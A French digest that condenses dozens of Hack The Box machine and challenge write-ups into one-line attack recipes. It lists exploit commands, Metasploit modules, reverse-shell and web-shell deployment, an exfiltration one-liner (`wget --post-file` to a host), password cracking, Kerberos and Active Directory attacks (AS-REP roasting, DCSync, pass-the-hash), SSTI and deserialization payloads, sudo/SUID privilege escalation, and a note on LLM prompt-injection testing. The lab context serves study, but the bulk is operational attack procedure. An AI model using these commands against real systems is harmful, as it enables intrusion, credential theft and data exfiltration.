- **OpenNetAdmin** : `/ona/` en version 18.1.1 → `python3 ona-rce.py check http://<REDACTED>/ona/` puis `python3 ona-rce.py exploit http://<REDACTED>/ona/`, en URL-encodant la charge dans Repeater si elle est rejetée.
- **Clé SSH chiffrée** : clé privée trouvée et identifiants MySQL en clair dans la configuration → `python3 /usr/share/john/ssh2john.py <REDACTED> > hash.txt`, `john --wordlist=rockyou.txt hash.txt`, `chmod 600` avant connexion ; tester la paire MySQL en SSH et tunnels locaux pour les sites internes.
- **Pandora CVE-2021-32099** : version vulnérable → SQLi pour extraire des identifiants, tester SSH, puis `ssh-keygen` et `chmod -R 777 .ssh` ; compléter par `nmap -sU` si le scan TCP est pauvre.
- **Calculatrice filtrée** : validateur côté client qui bloque les caractères → intercepter dans Burp, URL-encoder un payload alternatif et tester un traversal de chemin.
- **exiftool CVE-2022-44268** : service qui rétraite les images uploadées → soumettre un PNG crafted pour lire un fichier distant via les métadonnées.
- **Redis non authentifié** : port 6379 ouvert sans auth → `ssh-keygen -t rsa` puis écrire la clé publique dans `authorized_keys` via Redis.
- **Webmin CVE-2019-12840** : Webmin accessible avec des identifiants valides → `msf exploit(webmin_packageup_rce) > exploit` pour root ; si le PoC exige une session, se connecter d'abord à l'interface.
- **SUID base64** : binaire `base64` avec bit setuid → l'utiliser pour lire des fichiers appartenant à root.
- **CVE-2023-41425** : service exposé correspondant à la version vulnérable → récupérer et exécuter l'exploit public téléchargé.
- **pfSense 2.1.3** : version détectée par nmap → `use exploit/unix/http/pfsense_graph_injection_exec`, et relancer gobuster avec `-x php,txt,html` si le scan muet ne donne rien.
- **SQLPad 6.10.0 SSTI** : version de SQLPad identifiée → `git clone https://github.com/shhrew/CVE-2022-0944` puis exécuter `main.py`.
- **Responder** : environnement Windows sans identifiants → `sudo responder -A -v -I <IFACE>` pour capturer des hashes NTLM.
- **Hash durci dans un partage** : partage `support-tools` contenant un hash → l'extraire puis `impacket-getST <DOMAINE>/<COMPTE>$ -spn http/<DC> -hashes :<REDACTED> -impersonate <REDACTED>`.
- **Magento** : gobuster révèle l'administration → `magescan`, puis exploiter 37977/37811 en corrigeant la regex attendue (`ga=` → variante `2y`).
- **Upload Magento** : admin accessible → créer une catégorie active puis uploader un reverse shell avec double extension.
- **Sudo vi** : `sudo -l` autorise `vi` → `sudo /usr/bin/vi <FICHIER> -c ':!/bin/sh'`.
- **LFI Tomcat** : paramètre `file` dans la page « News » → `file=../../tomcat-users.xml` puis générer un hash de mot de passe avec `openssl passwd`.
- **Déploiement WAR** : identifiants Tomcat obtenus par LFI → `curl -T shell.war 'http://<REDACTED>/manager/text/deploy?path=/<REDACTED>'` ou `use exploit/multi/http/tomcat_mgr_deploy`.
- **CVE-2024-41817** : seul SSH et HTTP ressortent du scan → `nmap -sSCV -p- --min-rate 10000 <REDACTED> -oN nmap_initial.txt` puis appliquer l'exploit public de la version identifiée.
- **Injection LaTeX** : formulaire qui compile du LaTeX → tester `\input{/etc/passwd}` et `\write18{id}` avant d'élargir.
- **Authorized_keys écrasée** : commentaires HTML qui mentionnent un webshell puis droits d'écriture → tester les noms de shells classiques, utiliser « Execute », supprimer les clés présentes dans `.ssh`, déposer la sienne et se reconnecter.
- **Sudo Lua** : sudo autorise l'interpréteur Lua → `sudo -u <REDACTED> /home/<REDACTED>/luvit privesc.lua`.
- **Nostromo RCE** : version du serveur web révélée par nmap → `use exploit/multi/http/nostromo_code_exec`.
- **Backup SSH** : archive `.tgz` de sauvegarde accessible → `tar xzvf backup-ssh-identify-files.tgz`, `chmod 600 id_rsa`, `ssh -i id_rsa <REDACTED>@<REDACTED>`.
- **Sudo pager** : sudo ouvre un pager sur des journaux → faire défiler jusqu'à la fin puis taper `!/bin/sh` dans le pager.
- **Port forwarding SSH** : port applicatif 8000 inaccessible depuis l'attaquant → `ssh -L 8000:<REDACTED>:8000 <REDACTED>@<DOMAINE>` puis rediriger le navigateur vers le port local.
- **Vhosts Underpass** : gobuster vhost ne renvoie rien → basculer sur `ffuf -u <URL> -w subdomains-top1million-20000.txt -H 'Host: FUZZ.<REDACTED>' -ac`.
- **Compilation sans shell** : exploit C à transférer → compiler, encoder en base64 puis URL-décoder dans le paramètre vulnérable pour déclencher le reverse shell ; utiliser chisel pour le pivot.
- **Session sqlmap** : injections SQL multiples à reprendre → relancer sqlmap avec sa session sauvegardée, puis chercher un mot de passe dans la configuration et une clé SSH dans le home.
- **Heartbleed** : `nmap -p 443 --script ssl-heartbleed <REDACTED>` positif → `searchsploit heartbleed`, récupérer la clé privée en hex, puis supprimer les espaces inter-caractères dans Burp.
- **phpbash** : gobuster révèle `/phpbash.php` → utiliser le webshell pour `wget`/`curl` un reverse shell dans le seul dossier writable, `/var/www/html/uploads`.
- **Proxy SSH et Burp** : site interne accessible seulement depuis la cible → configurer Burp derrière le proxy SSH puis `proxychains curl http://<REDACTED>/uploads/<REDACTED>.phtml`.
- **BloodHound AD** : identifiants de domaine obtenus → `bloodhound-python -c all -u <REDACTED> -p <REDACTED> -d <DOMAINE> -ns <REDACTED>` puis marquer le compte cible comme possédé dans BloodHound CE et chercher les permissions sortantes.
- **AS-REP roast** : compte sans préauthentification → récupérer le hash Krb5AsRep puis `john --wordlist=rockyou.txt hash`.
- **NTDS.dit** : contrôleur de domaine accessible avec des droits suffisants → `secretsdump.py` sur NTDS.dit puis Pass-The-Hash avec le hash administrateur.
- **DLL Evil-WinRM** : session WinRM avec upload disponible → `x86_64-w64-mingw32-gcc -o windowscoredeviceinfo.dll pwn.c -shared` puis `upload` via Evil-WinRM.
- **Mimikatz sur dump** : fichier DMP de mémoire trouvé → l'analyser avec mimikatz ou un script Python équivalent pour retrouver des secrets.
- **Icinga path traversal** : Icinga Web exposé → tester les traversées de chemin documentées, puis uploader chisel et ouvrir un tunnel.
- **Gitea non identifié** : fingerprint nmap avec un en-tête `Set-Cookie` propre à Gitea et titre « Git » → identifier Gitea puis générer un reverse shell `msfvenom` dans un dépôt accessible.
- **Hash Werkzeug** : hash de base de données au format Werkzeug → reformater en `<HMAC>:<itérations>:<sel base64>:<hash base64>` puis `hashcat`.
- **Exif et noms d'utilisateurs** : site complet miroir → `wget --mirror` puis `find . -type f -exec exiftool {} \;` pour extraire les noms des métadonnées.
- **Kerbrute downgrade** : mauvais type de hash Kerberos récupéré → forcer la récupération en etype 18.
- **PCAP Kerberos** : capture contenant une authentification → extraire le hash krb5pa puis le cracker.
- **Null byte dans un ZIP** : upload d'archive acceptant du PHP → insérer un octet nul dans le nom de fichier pour contourner le contrôle d'extension.
- **SCF coercion** : partage SMB inscriptible → déposer un fichier `.scf` pointant vers l'hôte attaquant pour capturer un NetNTLMv2.
- **Double hop** : kerberoasting impossible depuis la session WinRM → `MakeToken` puis DCSync avec le hash kerberoasté.
- **Apache Directory Studio** : annuaire LDAP modifiable → ajouter le compte au groupe sudo puis `sudo su`.
- **BloodHound pwdLastSet** : exporter les propriétés des comptes → filtrer avec `jq` sur `pwdLastSet` pour repérer les changements de mot de passe simultanés.
- **DNSUpdate** : service de mise à jour DNS dynamique → ajouter un enregistrement pointant vers l'attaquant pour capturer des hashes NTLM.
- **gMSA** : compte de service avec gMSA → `gMSADumper.py` puis `impacket-psexec -k -no-pass`.
- **MonitorsThree** : Cacti vulnérable à une injection SQL time-based (CVE-2024-25641) → extraire le hash admin (mode 3200), le cracker, puis uploader le payload PHP et utiliser la clé SSH trouvée dans le home.
- **Napper vhost** : énumération vhost vide → basculer sur ffuf avec en-tête Host FUZZ, compiler l'exploit, l'encoder en base64 et le décoder via l'URL pour déclencher le shell.
- **Oouch OAuth** : `redirect_uri` modifiable → injecter un XSS pour voler le cookie de session administrateur ; Wireshark révèle l'en-tête Cookie masqué par SimpleHTTPServer, et une variable non assainie passée à iptables donne une injection de commande.
- **Ligolo-ng** : pivot vers un réseau interne Windows → `ip tuntap add user <REDACTED> mode tun ligolo`, `ip route add <REDACTED> dev ligolo`, agent Windows et proxy Linux.
- **SPN Injection et faketime** : ticket Kerberos expiré → `faketime '<DATE>' impacket-getTGT '<DOMAINE>/<COMPTE>$:<REDACTED>'` puis abus de délégation contrainte.
- **Reel .hta/.rtf** : document `.docx` avec métadonnées exploitables → `exiftool`, héberger le `.hta`, générer le `.rtf` avec l'exploit public et un payload msfvenom sur le port 443.
- **Entrées vides** : write-ups réduits au titre (GreenHorn, Late, LinkVortex, Paper, PC, Photobomb, Precious, Previse, RedPanda, Return, ScriptKiddie, Shoppy, Soccer, Squashed, Stocker, Trick, Validation, WingData, 410 Deleted) → ne pas en déduire de technique, chercher une source externe avant de les utiliser comme preuve.
- **CVE / document office** : Reel montre un RTF piégé servi avec un HTA → générer le document avec `python2 cve-2017-0199_toolkit.py -M gen -w <REDACTED>.rtf -u http://<REDACTED>/<REDACTED>.hta -t RTF -x 0`, puis récupérer les métadonnées avec `exiftool` pour identifier un contact exploitable.
- **SMB / Kerberoasting** : Sizzle (1) dépose un fichier `.scf` dans un partage public pour forcer une connexion UNC vers l'attaquant, puis `powershell -version 2`, PowerView pour lister les comptes avec SPN, kerberoasting et crack avec John the Ripper → enchaîner sur `lsadump::dcsync` puis un pass-the-hash via `wmiexec.py -hashes <REDACTED> <REDACTED>@<REDACTED>`.
- **WinRM / hash NT** : Sizzle (2) révèle les ports 5985/5986 après un scan complet → `nmap -p 5985,5986 -sV -sT -sC <REDACTED>` puis `smbclient //<REDACTED>/C$ -U <REDACTED> --pw-nt-hash <REDACTED>` ; soumettre le service non identifié au fingerprint Nmap.
- **CVE connue** : Snoopy cite CVE-2023-20052 et un service SMTP → `nmap -sC -sV -p- -PN <REDACTED>`, télécharger le fichier vulnérable avec `curl`, puis élever un serveur SMTP Python local pour capturer le trafic déclenché.
- **KeePass / token** : Tally expose une base KeePass et un SharePoint → `python keepass2john.py <REDACTED>.kdbx > <REDACTED>` pour obtenir un hash crackable, puis `web_delivery` + RottenPotato quand aucun token d'usurpation n'est disponible.
- **LFI / SSRF filtrée** : Travel (1) montre une blacklist de chaînes contre LFI, injection de commandes et SSRF → chercher une sauvegarde WordPress, cracker le hash du compte, puis contourner le filtre memcache via gopher.
- **Gopher / pivot LDAP** : Travel (2) confirme que le gopher contourne le refus memcache → générer le payload avec Gopherus (`php` + memcache), remplacer l'adresse bloquée par `<REDACTED>` dans la requête Burp, puis `ssh -L 389:<REDACTED>:389 <REDACTED>` et abuser de `sudo` en RSA.
- **Dump Git** : Vessel indique un dépôt `.git` exposé → `python3 GitDump/git-dump.py http://<REDACTED>` (ou `git-dumper.py`), analyser `git log` pour identifier un auteur, puis tester une injection SQL Node.js sur l'URL récupérée.
- **Intégration Git** : Visual propose l'upload d'un dépôt via l'interface → pousser le projet modifié, téléverser les binaires (`FullPowers`, `nc`) et déclencher l'exécution côté serveur.
- **SQLi + SMTP** : Writer montre une injection UNION sur le login → `sqlmap` ou UNION manuel pour lire des fichiers internes, `hashcat -m 10000 <REDACTED> <REDACTED>` pour le hash, puis copier la clé SSH privée et `ssh -i <REDACTED> <REDACTED>@<REDACTED>` avant l'escalade SMTP.
- **XSS → SSRF → RCE** : Bankrobber utilise une XSS pour atteindre une page réservée à localhost → injecter le vecteur, lire le source de « Backdoorchecker » via SQLi (`sqlmap`), puis exploiter l'injection de commandes ; un long paramètre révèle un débordement de buffer menant à l'exécution arbitraire.
- **Méthodologie inscription** : « Breaking the University » exige des preuves horodatées → capturer la requête/réponse dans Burp avec timestamp, lancer `ffuf`, `gobuster`, `nikto`, `wappalyzer`, puis documenter explicitement le payload, la chaîne d'exploit et le code Python/Bash.
- **SQLi empilée** : DarkCorp (1) montre un formulaire POST avec clé aléatoire → rejouer dans Burp, injecter une requête qui ferme la déclaration originale, puis `hashcat` et CrackStation pour les hash non cassés.
- **RPC / XSS encodée** : Derailed cible openmediavault → encoder le vecteur XSS en codes caractères, l'injecter dans le paquet, puis utiliser le RPC pour insérer une clé SSH root.
- **AD / Kerberos** : Rebound fournit une liste de comptes → `impacket-GetNPUsers -dc-ip <REDACTED> -request '<REDACTED>/' -usersfile <REDACTED> -format hashcat`, `bloodhound-python --zip -c All -u <REDACTED> -p <REDACTED> -dc <REDACTED> -d <REDACTED> -ns <REDACTED> --dns-timeout 30 --dns-tcp`, crack mode 5600, puis vérifier la délégation dans BloodHound avant de tenter `getST`.
- **WordPress / privesc Linux** : Brainfuck combine un site WP et un SSH en clé uniquement → `wpscan` pour plugins/backups, `nmap -n -v -sT -A <REDACTED>`, puis `linpeas.sh` en priorisant les entrées rouges/jaunes.
- **Pivot / PKINIT** : DarkCorp (2) nécessite un accès interne → monter Ligolo, scanner le réseau, `python3 gettgtpkinit.py -pfx-base64 <REDACTED> <REDACTED> <REDACTED>.ccache`, dump SAM avec NetExec, puis exploiter un `GenericWrite` identifié dans BloodHound avec `impacket-getTGT -hashes :<REDACTED> -principalType NT_ENTERPRISE <REDACTED>`.
- **Upload de web shell** : Hathor refuse l'ASPX direct → modifier le nom de fichier dans Burp, tester un ZIP contenant un shell et vérifier le comportement d'extraction (zip slip) avant de déposer l'web shell classique.
- **Token anti-CSRF** : Hercules (1) exige un jeton frais par POST → faire un GET sur `/login`, extraire le jeton caché par regex (ou depuis le cookie), puis rejouer chaque tentative avec un jeton neuf, y compris en parallèle.
- **Injection LDAP** : Hercules (2) stocke des mots de passe dans des descriptions → injecter un filtre LDAP pour énumérer les comptes et leurs descriptions, cracker le NTLM issu du PKINIT, générer TGT/TGT service avec `impacket-getTGT` et `impacket-getST`, puis password spray.
- **SSRF interne** : Minion ouvre un formulaire d'exécution de commandes uniquement depuis l'interne → `nmap -sV -p- --open <REDACTED>`, injecter l'URL via SSRF, cracker le hash NTLM récupéré, puis monter le partage C$ avec les identifiants obtenus.
- **LFI → CMS → RCE** : Mist impose un LFI non authentifié avant l'accès admin → utiliser ce LFI pour se connecter à Pluck, uploader le payload PHP, l'invoquer via l'URL du CMS, puis préparer un relais NTLM (Petitpotam/PrinterBug/Responder) avec un lien partagé vers le binaire généré par msfvenom.
- **CVE Cacti** : MonitorsFour correspond à CVE-2025-24367 → cloner le PoC, `curl http://<REDACTED>/user?token=<REDACTED>`, et remplacer manuellement les retours à la ligne dans Burp car `Ctrl-U` ne les encode pas ; utiliser le PoC avec `-u`, `-p`, `-i`, `-l`, `-url`.
- **Hash Keccak** : Multimaster indique des hash dupliqués, quatre uniques → dédupliquer puis `hashcat -m 10800 -a 0 -o <REDACTED>.cracked <REDACTED> <REDACTED>` (Keccak-384/SHA2-384), puis uploader `nc.exe` et démarrer le service.
- **Exploit SFTP** : Nightmare expose HTTP/80 et SSH/2222 → tester une injection SQL en second temps, se connecter en SSH, puis lancer l'exploit SFTP en tant que compte FTP pour obtenir root.
- **SSRF → Docker** : Oouch montre une boîte de messages sensible au SSRF/injection de commandes → injecter le payload, traverser vers le conteneur avec `ssh -i <REDACTED> <REDACTED>@<REDACTED>`, `scp` le binaire `nc`, puis adapter l'exploit uWSGI à Python 3.
- **pearcmd.php** : Pterodactyl expose SSH/22 et HTTP/80 → appliquer la technique générique `pearcmd.php` LFI-to-RCE, écrire un web shell puis l'inclure dans une seconde requête ; contourner la restriction de session clavier via `scp payload.img <REDACTED>@<REDACTED>:/tmp/payload.img`.
- **Secrets manager local** : Sink montre un cookie admin à remplacer et un endpoint AWS local → échanger le cookie, décoder la valeur base64, interroger `aws --endpoint-url="http://<REDACTED>:4566/" secretsmanager get-secret-value --secret-id <REDACTED>`, puis se connecter en SSH avec la clé publique trouvée dans le profil Git.
- **Docker credential helper** : Sorcery fournit un dépôt Git interne et un token renvoyé en JSON et en cookie → `sudo -u <REDACTED> strace sudo -u <REDACTED> docker login`, puis `strings docker-credential-docker-auth` pour extraire le secret.
- **LDAP / base64** : Cascade (1) expose LDAP sans service web → `ldapsearch -x -b 'dc=<REDACTED>,dc=<REDACTED>' -H ldap://<REDACTED>`, décoder la chaîne base64 avec `echo '<REDACTED>' | base64 -d`, puis déchiffrer le hash AES.
- **Orientation domaine** : Cascade (2) révèle le domaine Windows dans la sortie Nmap → `nmap -A <REDACTED>`, ajouter le domaine à `/etc/hosts`, puis interroger LDAP avec `ldapsearch`.
- **Sans web / Kerberos** : Cascade (3) n'a ni 80 ni 443 mais LDAP/Kerberos → `crackmapexec smb <REDACTED>` et `crackmapexec winrm <REDACTED>`, `smbclient --no-pass -L \\<REDACTED>`, puis tenter `GetNPUsers` et un upload PowerShell (Invoke-WebRequest + FTP).
- **Chaîne de CVE** : DevArea illustre CVE-2022-46364 (XOP Include SSRF lecture de fichiers) puis CVE-2024-45388 (injection middleware HoverFly RCE) → `nmap -sV -sC <REDACTED>`, exécuter le PoC Python du XOP puis injecter le middleware.
- **Privesc via config /tmp** : Jupiter (YouTube) montre un binaire sudo lisant sa config dans `/tmp` → `strace` le binaire, modifier le fichier de configuration pour copier une clé publique dans `.ssh` de root, et prévoir un cron de secours.
- **Wordlist / service** : Monteverde (YouTube) génère une liste à partir de règles → `hashcat --stdout -r <REDACTED> <REDACTED> > <REDACTED>`, puis valider les identifiants avec `crackmapexec smb/ldap`.
- **SSTI Jinja2** : Sandworm (YouTube) place un vecteur SSTI/XSS dans un nom de clé publique → tester `{{7*7}}` puis un payload Jinja2 RCE, récupérer des identifiants, abuser d'un cron pour revenir au premier compte, et contourner le jail (chisel indisponible).
- **Virtual hosts** : Helix (2) ne révèle rien avec un scan standard → `nmap -p- -sV -sC -T4 <REDACTED>` puis `ffuf` sur l'en-tête Host pour trouver le vhost applicatif.
- **Mirth Connect** : les deux write-ups Interpreter pointent CVE-2023-43208 → `curl -sk -H 'X-Requested-With: XMLHttpRequest' https://<REDACTED>/api/server/version`, puis envoyer du XML au canal qui formate une chaîne Python (SSTI) pour obtenir un RCE pré-authentifié.
- **Jupyter / simulateur** : Jupiter (1) enchaîne SQLi, simulateur réseau, Notebook Jupyter et application satellite → `wget <REDACTED>/chisel`, écrire la clé publique dans la config du simulateur pour qu'elle soit copiée dans `.ssh`, créer un tunnel SSH et recharger l'UI avec le token trouvé.
- **Insertion de clé SSH** : Jupiter (2) échoue avec gobuster → `nmap -sC -sV -p- -PN <REDACTED>`, puis insérer la clé publique dans les fichiers autorisés pour obtenir un shell SSH.
- **Partage Logs** : Logging montre un hash NT récupéré → `netexec smb <REDACTED> -u <REDACTED> -p <REDACTED>`, répéter sur `ldap` et `winrm`, puis `netexec smb <REDACTED> --share Logs --dir .` pour lire les journaux.
- **Dérive de temps** : PingPong (5) indique une anomalie temporelle → comparer `sudo timedatectl` et resynchroniser avec `sudo ntpdate <REDACTED>` avant de rejouer les mécanismes dépendants du temps.
- **DnsAdmins / DLL** : Resolute (1) donne le droit de charger une DLL → générer le payload avec Metasploit, l'héberger via `python3 smbserver.py -smb2support <REDACTED> <REDACTED>`, puis déclencher son exécution sur le contrôleur.
- **Énumération NetBIOS** : Resolute (2) révèle le domaine via Nmap → `nmap -sC -sV <REDACTED>`, interroger NetBIOS, puis préparer les escalades successives vers le compte intermédiaire et root.
- **SSTI / GPG** : Sandworm (1) confirme un vecteur SSTI fonctionnel → `python3 <REDACTED>.py`, vérifier l'effet sur la clé GPG pour confirmer l'exécution avant de l'élargir.
- **Contact form + jail** : Sandworm (2) rejette certains caractères dans le nom de clé → tester XSS et SSTI séparément, générer une clé avec le vecteur, exploiter le lien symbolique `python3 -> /usr/bin/python3.10`, puis récupérer les identifiants via cron (MySQL et chisel absents).
- **Challenge Python** : Snake fournit un script `.py` → identifier l'extension, lire le source et exécuter le fichier dans un terminal pour observer le comportement attendu.
- **PDF / hashcat** : 0ld is g0ld extrait un hash de document → `hashcat -m 10400/10500 <REDACTED> <REDACTED>` (mode PDF MD5/SHA2/RC4/AES) après extraction du hash.
- **SQLi aveugle concurrente** : 0xBOverchunked montre un WAF inefficace derrière des requêtes préparées et un autre paramètre vulnérable → écrire l'exploit en Go avec goroutines pour accélérer l'extraction booléenne.
- **ECDLP** : 400curves fournit le serveur Python et une courbe → importer les fonctions SageMath et résoudre le logarithme discret sur la courbe.
- **Reverse / OpenSSL ancien** : RetoRetro référence des chaînes OpenSSL → compiler OpenSSL 1.1.1s (`./config - prefix=<REDACTED> - openssldir=<REDACTED>`), `export LD_LIBRARY_PATH=<REDACTED>`, puis `strings` et suivre le flux de texte dans GDB.
- **Index de write-ups** : GitHub (Esther7171) résume Nmap, Python, DNS, OSINT, ffuf, SQLi, XSS, LFI, injection de commandes, buffer overflow et CVE-2023-30253 → l'utiliser comme check-list de techniques à tester sur les challenges équivalents.
- **OSINT / encodage** : Medium OSINT et Easy OSINT signalent un identifiant par défaut et une chaîne encodée → ne jamais réutiliser la valeur brute, la remplacer par `<REDACTED>`, puis `base64 -d` sur la chaîne trouvée.
- **Pwn basique** : Ropme demande de vérifier les protections → `checksec --file=<REDACTED>`, `gdb <REDACTED>` pour calculer l'offset, puis adapter l'exploit au service distant.
- **Format string** : A Nightmare On Math Street exploite `%n` → tester les 50 premières positions de pile avec un script Python, repérer l'adresse contrôlée sous GDB, puis écrire la valeur voulue avec le spécificateur de format.
- **Chiffrements Python (sources)** : AbraCryptabra, AESWCM, BFD56, binary basis, brevi moduli, Copperbox, CryptoConundrum et Blessed fournissent `server.py` → copier la fonction de chiffrement en local, fixer l'entrée et inverser l'opération pour retrouver la clé ou le message.
- **Chiffrements Python (maths)** : Bank-er-smith, baby quick maffs, Brainy's Cipher, Composition, Confidentiality et Converging Visions donnent une relation mathématique → transcrire la formule dans Python/SageMath et résoudre l'inconnue à partir des sorties du serveur.
- **Exploit local** : AbuseHumanDB mentionne une stratégie d'exploit et un serveur HTTP Python → reproduire le service en local avec `python3 -m http.server`, puis développer l'exploit contre cette instance avant de le rejouer à distance.
- **Collision de hash** : AHS512 demande un message produisant le même hash → analyser la fonction fournie et construire une collision (ou un préimage selon le mode) avec un script Python.
- **Artifacts NumPy** : AI Space pointe un suffixe de fichier vers un tableau NumPy → créer un venv propre (`python -m venv <REDACTED>`), charger l'array avec `numpy.load` et inspecter les champs avant d'écrire l'exploit.
- **Déobfuscation** : Alien Cradle montre des chaînes signées puis un payload compressé → déobfusquer les chaînes, décoder/ décompresser la charge utile et analyser le code avant exécution.
- **Patch de binaire** : Alien Saboteaur nécessite une bibliothèque spécifique → lancer un conteneur Ubuntu 22.04, récupérer library et loader, patcher le binaire, puis `gdb` sur la boucle qui compare les caractères et `pwn.xor` pour reconstruire la clé.
- **Collisions MD5** : alphascii clashing et Colliding Heritage exigent deux chaînes de même MD5 → utiliser une paire de blocs hexadécimaux connus pour collisionner, vérifier que l'ajout du même suffixe conserve la collision, puis soumettre les deux identifiants alphanumériques.
- **Injection PIL** : Amidst Us (Flask, CVE-2022-22817) ne valide pas le paramètre RGB → injecter une expression Python via `curl http://<REDACTED>/api/alphafy -d <REDACTED>` et confirmer le RCE aveugle par un délai supérieur à 5 secondes.
- **Chaîne d'encodages** : Ancient Encodings convertit base64 → décimal → hexadécimal → inverser dans l'ordre : convertir l'hex en bytes puis appliquer `base64.b64decode`.
- **Instance locale** : Android-in-the-middle fournit le script Python de lancement → exécuter l'instance locale, identifier le flux HTTP entre les composants, puis intercepter avec un proxy.
- **Certificate pinning** : APKrypt impose de contourner l'épinglage → créer un venv Frida, `adb shell "chmod 755 /data/local/tmp/frida-server"`, charger le script de dépinning, modifier le hash dans le smali si besoin, puis lire la réponse dans Burp.
- **PowerShell caché** : Artifact Of Dangerous Sighting cache un script en base64 dans un flux NTFS → décoder la commande `-ep bypass`, lire `C:\<REDACTED>:hidden.ps1`, puis télécharger les outils via `curl -s -x socks5h://<REDACTED>:9050 <REDACTED> -o <REDACTED>`.
- **Payload chiffré** : Automation renvoie des données base64 → extraire la clé AES du script, puis déchiffrer chaque payload avec `from base64 import b64decode as b64d` et AES en mode indiqué par le source.
- **Cookie base64** : baby auth montre un cookie décodable → `b64decode` le cookie (après URL-decode), modifier le champ identifiant puis le réencoder pour usurper l'accès.
- **Sandbox JS** : baby breaking grad s'échappe d'un bac à sable → chercher un test de pull request contenant un exploit, confirmer l'exécution arbitraire de JavaScript dans Burp Repeater (RCE aveugle), puis vérifier les permissions avec `chmod 600 /entrypoint.sh`.
- **Double contrôle d'accès** : baby CachedView indique deux vérifications contournables → héberger le contenu avec `python -m http.server` et servir la ressource « internal » pour satisfaire les deux tests.
- **Exécution Python** : baby interdimensional internet expose une fonction qui évalue du code → utiliser un payload Python différent de celui du premier exercice pour obtenir un RCE.
- **Hash admin** : baby nginxatsu fournit le hash du compte administrateur → soumettre directement le hash (`<REDACTED>`) dans le champ prévu au lieu d'un mot de passe clair.
- **SSTI filtrée** : baby ninja jinja (Flask/Jinja2) bloque certains caractères → répartir les caractères du payload sur plusieurs paramètres de query string, puis automatiser l'exécution de commandes avec un script Python.
- **Debug binaire** : Baby RE demande la valeur de clé attendue → `gdb <REDACTED>` et inspecter la comparaison pour lire la valeur attendue dans le registre ou la mémoire.
- **Broken access control** : baby todo or not todo fournit le source Flask → repérer la route sans vérification d'appartenance et accéder directement à la ressource d'un autre compte.
- **XXE** : baby WAFfles order signale une analyse XML → injecter une entité externe dans le corps XML et lire un fichier local via la réponse.
- **Désérialisation Python** : baby website rick combine Flask, SSTI et cookie base64 → `b64decode` le cookie, reconnaître un objet pickle, puis forger un objet avec `__reduce__` pour exécuter du code.
- **Bash sans espaces** : Bashic Calculator bloque les espaces → utiliser l'expansion `{wget,--post-file,<REDACTED>,http://<REDACTED>}` et `wget --post-file` vers un `ncat` local pour exfiltrer le contenu.
- **JWT vérifié par bot** : BatchCraft Potions limite l'accès avec un token non vérifié → exploiter le bot pour qu'il envoie son cookie et récupérer un JWT valide ; `cookie-parser` et requêtes préparées écartent respectivement la forge directe et la SQLi.
- **Signature** : BBGun06 demande une signature sur un payload Python → réimplémenter la fonction de signature et afficher exactement la chaîne signée avec `print` avant de la soumettre.
- **Double digest SHA256** : Biased Heritage indique que la fonction concatène deux fois le digest → exploiter la troncature ou la duplication pour satisfaire la comparaison côté serveur.
- **XOR** : BinCrypt Breaker se résout avec `from pwn import xor` → récupérer les bytes connus (plaintext/clé) et reproduire l'opération XOR pour déchiffrer la sortie.
- **Base64** : BitsNBytes (1) renvoie une chaîne apparemment base64 → la décoder en Python (`base64.b64decode`) après avoir identifié l'alphabet dans le script fourni.
- **JS markdown** : BlinkerFluids exécute du JavaScript via `---js` → envoyer `'{"markdown_content":"---js\n((require(\"child_process\")).execSync(\"<REDACTED>\"))\n---RCE"}'` et écrire le résultat dans un fichier statique accessible.
- **Clé AES prévisible** : Bloom Bloom chiffre plusieurs messages avec `AES` dont la clé est `SHA256` d'une valeur connue → calculer cette clé à partir du source et déchiffrer tous les messages.
- **JWKS forgé** : Breaking Bank extrait l'e-mail du payload JWT après vérification de l'en-tête → modifier l'en-tête (JWKS/`kid`) pour pointer vers une clé contrôlée et forger un token valide.
- **NoSQLi** : CandyVault (Flask/MongoDB) accepte des objets là où des chaînes sont attendues → envoyer des comparaisons MongoDB sous forme de dictionnaire pour bypasser l'authentification.
- **Token JWT** : CDNio renvoie un JWT dans la réponse et refuse un payload invalide → décoder le token, modifier le champ `sub` puis resigner avec l'algorithme indiqué dans l'en-tête.
- **SSTI Werkzeug** : Chainsmoker affiche `Werkzeug/2.1.2 Python/3.8.10` → tester les payloads SSTI dans Burp, puis injecter du code Python pour obtenir un RCE.
- **Binaire .NET** : ChromeMiner révèle un exécutable C#/.NET via `strings` → repérer les deux grands tableaux de chaînes et les suivre dans le décompilateur pour retrouver la logique secrète.
- **QKD** : Clutch fournit un Python implémentant un échange de clés quantique → étudier les chaînes de sifting échangées entre Alice et Bob, reproduire la détection d'erreurs dans un REPL avec une petite clé, puis extrapoler.
- **GTFOBins zip** : Compressor montre `sudo zip` avec options de test → `sudo zip <REDACTED> /etc/hosts -T -TT 'sh #'` (ou `sudo install -m =xs $(which zip) .`) pour obtenir un shell root.
- **Arrondi Python** : Computational Recruiting précise que `round()` utilise l'arrondi bancaire → prévoir les valeurs à `.5` et calculer avec Python plutôt qu'avec un arrondi classique.
- **Prompt injection** : la entrée « 404 Hack Lab. 256 » (AI LLM prompt injection) et « 410 Deleted by author » (alignement de Prometheon) pointent vers l'injection de prompt → tester les frontières d'alignement du modèle avec des instructions indirectes et vérifier quelle sortie est réellement exécutée.
- **Corpus lacunaire (machines)** : Retire, 404 LazyHackers, Absolute, Anubis, Cobblestone (2 entrées vides), Corporate, CrossFitTwo, CTF, Dyplesher, Ethereal, Fatty, Fighter, Fulcrum, Rope, Infiltrator, Jail, Just a moment… (insane), Mischief, Response et Stacked ne contiennent que « Ready. Set. PWN! » ou rien → récupérer la page archivée/cachée ; si aucun signal n'apparaît, écarter l'entrée du corpus plutôt que d'inventer une technique.
- **Corpus lacunaire (medium)** : 410 Deleted by author, la seconde entrée DevArea, la première Helix, Just a moment…, les 2e et 3e Logging, Page not found | HavocSec, les quatre premières PingPong et la 3e Resolute sont vides → vérifier la source HTML ou le cache du write-up, puis ne retenir que les techniques confirmées par une autre entrée du lot.
- **Corpus lacunaire (challenges)** : les quatre 410 account suspended, 410 post suspended, 7rocky, 0xrick, GitBook, GitHub Hackplayers, GitHub rishitsaiya, Anti Flag, Arranged, Art, baby BoneChewerCon, Baby Crypt, la seconde BitsNBytes, Branching Tactics, Canvas et Classic, yet complicated! n'ont aucun contenu technique → les traiter comme des index morts : tenter la récupération archivée, sinon les exclure de l'extraction de patterns.
